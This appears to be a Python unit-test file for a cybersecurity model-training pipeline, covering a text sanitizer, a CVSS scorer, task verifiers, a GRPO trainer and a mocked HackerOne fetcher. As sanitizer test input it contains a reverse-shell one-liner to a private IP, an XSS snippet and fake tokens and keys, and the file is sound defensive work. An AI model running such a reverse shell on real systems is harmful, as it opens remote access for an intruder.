"""Offline unit tests for Cybersecurity sanitizer, verifiers, datasets, GRPO, and benchmarks."""
import os
import tempfile
import torch

from transformer_impl.config import ExperimentConfig, ModelConfig, AttentionConfig, FFNConfig, PositionConfig, DatasetConfig, TrainConfig, GRPOConfig
from transformer_impl.model import Transformer
from transformer_impl.datasets import get_dataset_preparer
from transformer_impl.datasets.cyber_sanitizer import sanitize_security_text, sanitize_hackerone_record
from transformer_impl.verifiers import (
    compute_cvss_v31_base_score,
    get_verifier,
)
from transformer_impl.trainers import GRPOTrainer
from transformer_impl.eval import BenchmarkEvaluator


def test_sanitize_security_text_redacts_secrets_pii_urls_and_payloads():
    raw = (
        "Thanks for the report! Bounty awarded.\n"
        "GET /api/v1/users HTTP/1.1\n"
        "Host: internal-secret.acme.org\n"
        "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.abcdef123456.xyz987654321\n"
        "Cookie: sessionid=supersecret999\n"
        "Contact: alice@acme.org from 8.8.8.8 and ref https://nvd.nist.gov/vuln/detail/CVE-2021-44228\n"
        "Target URL: https://portal.acme.org/admin?password=MyPassword123\n"
        "AWS key AKIAIOSFODNN7EXAMPLE\n"
        "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQE\n-----END PRIVATE KEY-----\n"
        "PoC: <script>alert(1)</script> and bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
    )
    clean, stats = sanitize_security_text(raw)
    assert "AKIAIOSFODNN7EXAMPLE" not in clean
    assert "eyJhbGciOiJIUzI1NiJ9" not in clean
    assert "supersecret999" not in clean
    assert "alice@acme.org" not in clean
    assert "8.8.8.8" not in clean
    assert "MyPassword123" not in clean
    assert "BEGIN PRIVATE KEY" not in clean
    assert "<script>alert(1)</script>" not in clean
    assert "/dev/tcp/" not in clean
    assert "portal.acme.org" not in clean
    assert "internal-secret.acme.org" not in clean
    assert "Thanks for the report" not in clean
    # Preserve authoritative reference domain
    assert "nvd.nist.gov" in clean
    assert stats["secrets_redacted"] >= 5
    assert stats["pii_redacted"] >= 2
    assert stats["urls_sanitized"] >= 2
    assert stats["payloads_stripped"] >= 2


def test_sanitize_hackerone_record():
    row = {
        "title": "SSRF in webhook tester on https://hooks.victim.io",
        "weakness": {"name": "Server-Side Request Forgery (SSRF)"},
        "severity": {"rating": "high", "score": "8.6"},
        "cve_ids": ["CVE-2024-1234"],
        "vulnerability_information": (
            "The webhook preview endpoint fetched arbitrary URLs including metadata services. "
            "Bearer token Authorization: Bearer secret_token_abc12345 was exposed in response logs to bob@victim.io. "
            "Apply strict egress allowlists and enforce IMDSv2."
        ),
    }
    rec, stats = sanitize_hackerone_record(row)
    assert rec is not None
    assert rec["cwe"] == "CWE-918"
    assert rec["severity"] == "HIGH"
    assert rec["cvss"] == "8.6"
    assert "CVE-2024-1234" in rec["cve_ids"]
    assert "bob@victim.io" not in rec["text"]
    assert "secret_token_abc12345" not in rec["text"]
    assert "hooks.victim.io" not in rec["text"]
    assert "IMDSv2" in rec["remediation_hint"]
    assert stats["secrets_redacted"] >= 1

    short_rec, _ = sanitize_hackerone_record({"title": "Empty", "vulnerability_information": "Too short."})
    assert short_rec is None


def test_cvss_v31_official_vectors():
    cases = [
        ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", 10.0, "CRITICAL"),  # Log4Shell
        ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", 9.8, "CRITICAL"),
        ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", 7.5, "HIGH"),
        ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N", 5.3, "MEDIUM"),
        ("CVSS:3.1/AV:P/AC:H/PR:H/UI:R/S:U/C:L/I:N/A:N", 1.6, "LOW"),
        ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N", 0.0, "NONE"),
    ]
    for vec, exp_score, exp_sev in cases:
        score, sev = compute_cvss_v31_base_score(vec)
        assert abs(score - exp_score) < 1e-6, f"{vec}: expected {exp_score}, got {score}"
        assert sev == exp_sev, f"{vec}: expected {exp_sev}, got {sev}"


def test_cyber_verifiers():
    v = get_verifier("cyber")

    # CVSS
    assert v.verify("<think>...</think>\\boxed{10.0}", {"task_type": "cvss", "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"}) == 1.0
    assert v.verify("<think>...</think>\\boxed{9.8}", {"task_type": "cvss", "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"}) == 0.5
    assert v.verify("<think>...</think>\\boxed{2.0}", {"task_type": "cvss", "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"}) == 0.0

    # CIDR
    assert v.verify("<think>Mask /24</think>\\boxed{192.168.1.0}", {"task_type": "cidr", "expected": "192.168.1.0"}) == 1.0
    assert v.verify("\\boxed{254}", {"task_type": "cidr", "expected": "254"}) == 1.0
    assert v.verify("\\boxed{128}", {"task_type": "cidr", "expected": "254"}) == 0.0

    # IOC F1
    f1_full = v.verify("\\boxed{198.51.100.7, CVE-2021-44228}", {"task_type": "ioc", "expected": ["198.51.100.7", "CVE-2021-44228"]})
    assert f1_full == 1.0
    f1_half = v.verify("\\boxed{198.51.100.7}", {"task_type": "ioc", "expected": ["198.51.100.7", "CVE-2021-44228"]})
    assert 0.6 <= f1_half <= 0.7

    # MITRE / CWE
    assert v.verify("\\boxed{CWE-89}", {"task_type": "mitre_cwe", "expected": "CWE-89"}) == 1.0
    assert v.verify("\\boxed{T1059.001}", {"task_type": "mitre_cwe", "expected": "T1059.001"}) == 1.0
    assert v.verify("\\boxed{T1059}", {"task_type": "mitre_cwe", "expected": "T1059.001"}) == 0.5
    assert v.verify("\\boxed{T1110}", {"task_type": "mitre_cwe", "expected": "T1059.001"}) == 0.0

    # Sigma YAML
    good_sigma = "```yaml\ntitle: Test\nlogsource:\n  category: process_creation\ndetection:\n  sel:\n    CommandLine|contains: 'vssadmin'\n  condition: sel\n```"
    assert v.verify(good_sigma, {"task_type": "sigma", "expected": ["vssadmin"]}) == 1.0
    assert v.verify("not: [valid yaml", {"task_type": "sigma", "expected": ["vssadmin"]}) == 0.0

    # YARA
    good_yara = "```yara\nrule Test_Rule {\n  strings:\n    $a = \"AutoOpen\"\n  condition:\n    $a\n}\n```"
    assert v.verify(good_yara, {"task_type": "yara", "expected": ["AutoOpen"]}) == 1.0
    assert v.verify("rule Broken { condition: $a", {"task_type": "yara", "expected": ["AutoOpen"]}) == 0.0


def test_cybersecurity_datasets_offline():
    with tempfile.TemporaryDirectory() as tmp:
        base_cfg = {
            "vocab_size": 512,
            "max_seq_len": 256,
            "max_train_chunks": 24,
            "max_test_chunks": 6,
            "cache_dir": tmp,
            "offline_only": True,
            "seed": 42,
        }
        for name in ("pretrain_cybersec", "sft_cybersec", "dpo_cybersec", "grpo_cybersec"):
            ds = get_dataset_preparer(name)().prepare(base_cfg)
            assert len(ds.train_data) > 0, f"{name} returned empty train_data"
            assert len(ds.test_data) > 0, f"{name} returned empty test_data"
            assert ds.vocab_size > 0
            assert ds.tokenizer is not None

        # Verify SFT packing works too
        sft_packed = get_dataset_preparer("sft_cybersec")().prepare({**base_cfg, "packing": True})
        assert len(sft_packed.train_data) > 0

        # Verify GRPO items carry structured reference
        grpo_ds = get_dataset_preparer("grpo_cybersec")().prepare(base_cfg)
        assert isinstance(grpo_ds.train_data[0]["reference"], dict)
        assert "task_type" in grpo_ds.train_data[0]["reference"]


def test_grpo_trainer_cyber_verifier_and_benchmark():
    with tempfile.TemporaryDirectory() as tmp:
        grpo_ds = get_dataset_preparer("grpo_cybersec")().prepare({
            "vocab_size": 256,
            "max_seq_len": 160,
            "max_train_chunks": 6,
            "max_test_chunks": 4,
            "cache_dir": tmp,
            "offline_only": True,
        })
        cfg = ExperimentConfig(
            name="test_cyber_grpo",
            model=ModelConfig(
                d_model=32, num_layers=1, dropout=0.0, norm_type="rmsnorm", norm_placement="pre",
                attention=AttentionConfig(type="mha", num_heads=4),
                ffn=FFNConfig(type="swiglu", d_ff=64),
                position=PositionConfig(type="rope", max_len=256),
            ),
            dataset=DatasetConfig(name="grpo_cybersec", vocab_size=grpo_ds.vocab_size, max_seq_len=160),
            training=TrainConfig(batch_size=1, learning_rate=1e-4, tf32=False, fused_adamw=False, pin_memory=False),
            grpo=GRPOConfig(
                enabled=True, group_size=2, max_gen_length=16, dr_grpo=True,
                reward_fn="composite",
                reward_fn_config={"verifiers": [{"name": "cyber", "weight": 0.8}, {"name": "format", "weight": 0.2}]},
                mixed_precision=None, max_steps=1, log_interval=1, eval_steps=0, save_steps=0, eval_reasoning_samples=2,
            ),
        )
        model = Transformer(cfg, grpo_ds.vocab_size)
        trainer = GRPOTrainer(cfg, model, grpo_ds, device="cpu")
        trainer.ckpt_dir = os.path.join(tmp, "ckpts")
        os.makedirs(trainer.ckpt_dir, exist_ok=True)
        trainer.train()
        assert trainer.global_step == 1
        trainer.cleanup()

        ev = BenchmarkEvaluator(model, grpo_ds.tokenizer, device="cpu")
        res = ev.run_task("cyber_verifiable", limit=5, max_new_tokens=16)
        assert "pass@1" in res and "mean_score" in res and res["num_examples"] == 5.0


def test_hackerone_public_fetcher_mock_and_sanitization():
    import json
    import httpx
    from transformer_impl.datasets.hackerone_api import HackerOnePublicFetcher

    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/graphql":
            return httpx.Response(200, json={
                "data": {
                    "search": {
                        "total_count": 1,
                        "nodes": [{
                            "id": "gid-1",
                            "severity_rating": "High",
                            "cve_ids": ["CVE-2026-1111"],
                            "cwe": "Server-Side Request Forgery (CWE-918)",
                            "report": {
                                "_id": "999999",
                                "title": "SSRF via preview endpoint",
                                "disclosed_at": "2026-12-20T12:00:00Z",
                                "url": "https://hackerone.com/reports/999999",
                            },
                        }],
                    }
                }
            })
        if request.url.path == "/reports/999999.json":
            return httpx.Response(200, json={
                "id": 999999,
                "title": "SSRF via preview endpoint",
                "vulnerability_information": (
                    "Sending internal URLs to https://api.victim.test/preview exposed metadata. "
                    "Contacted sec@victim.test with Authorization: Bearer super_secret_tok12345 "
                    "and PoC <script>alert(1)</script>."
                ),
            })
        return httpx.Response(404)

    with tempfile.TemporaryDirectory() as tmp:
        out_path = os.path.join(tmp, "h1.jsonl")
        fetcher = HackerOnePublicFetcher(delay_seconds=0.0, transport=httpx.MockTransport(handler))
        rows, report = fetcher.fetch_and_sanitize(limit=1, output_path=out_path)
        assert len(rows) == 1
        assert report.kept_records == 1
        assert report.secrets_redacted >= 1 and report.pii_redacted >= 1 and report.urls_sanitized >= 1
        row = rows[0]
        assert "sec@victim.test" not in row["text"]
        assert "super_secret_tok12345" not in row["text"]
        assert "api.victim.test" not in row["text"]
        assert "<script>alert(1)</script>" not in row["text"]
        assert row["cwe"] == "CWE-918"
        assert row["prompt"] and row["response"]
        with open(out_path, encoding="utf-8") as f:
            parsed = json.loads(f.readline())
        assert parsed["report_id"] == "999999"

    # Graceful stop on HTTP 403 without crash
    blocked = HackerOnePublicFetcher(
        delay_seconds=0.0,
        transport=httpx.MockTransport(lambda req: httpx.Response(403, text="Forbidden")),
    )
    rows_b, _ = blocked.fetch_and_sanitize(limit=2)
    assert rows_b == []
    assert blocked.last_stop_reason is not None and "403" in blocked.last_stop_reason
